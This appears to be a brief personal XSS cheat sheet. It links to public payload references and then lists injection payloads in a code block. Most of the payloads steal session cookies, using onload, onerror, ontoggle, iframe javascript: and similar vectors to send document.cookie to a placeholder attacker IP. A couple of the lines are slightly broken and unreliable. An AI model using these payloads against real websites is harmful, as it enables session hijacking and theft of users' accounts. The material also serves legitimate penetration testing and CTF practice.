# Cheat Sheet
* http://www.xss-payloads.com/
* https://portswigger.net/web-security/cross-site-scripting/cheat-sheet
* https://owasp.org/www-community/xss-filter-evasion-cheatsheet
* http://seguretat.wiki.uoc.edu/index.php/XSS_Cheat_Sheet
* https://github.com/A1vinSmith/prompt-1-to-win-Solutions

# Fuzz characters and tags
Sometimes the filter treat specific tag differently. e.g. `<img>`

# Others 
```
0\"autofocus/onfocus=alert(1)--><video/poster/onerror=prompt(2)>"-confirm(3)-"

<img src="valid-image.png" onload="fetch('http://192.168.XX.XX/?c=' + document.cookie)">

'onload='let x = new Image;x.src="http://192.168.XX.XX/?"+document.cookie'

'onerror='var a = new Im-age;a.src="http://192.168.XX.XX/?"+document.cookie'

<svg onload="fetch('http://192.168.XX.XX/?c=' + document.cookie)"></svg>

'onload="fetch('http://192.168.XX.XX/?c=' + document.cookie)"></svg>

<iframe src="javascript:fetch('http://192.168.XX.XX/?c=' + document.cookie)"></iframe>

<meta http-equiv="refresh" content="0; url=http://192.168.XX.XX/?c=' + document.cookie">

<audio src="x" onerror="fetch('http://192.168.XX.XX/?c=' + document.cookie)"></audio>

<details ontoggle="fetch('http://192.168.XX.XX/?c=' + document.cookie)">
  <summary>Click me</summary>
</details>
```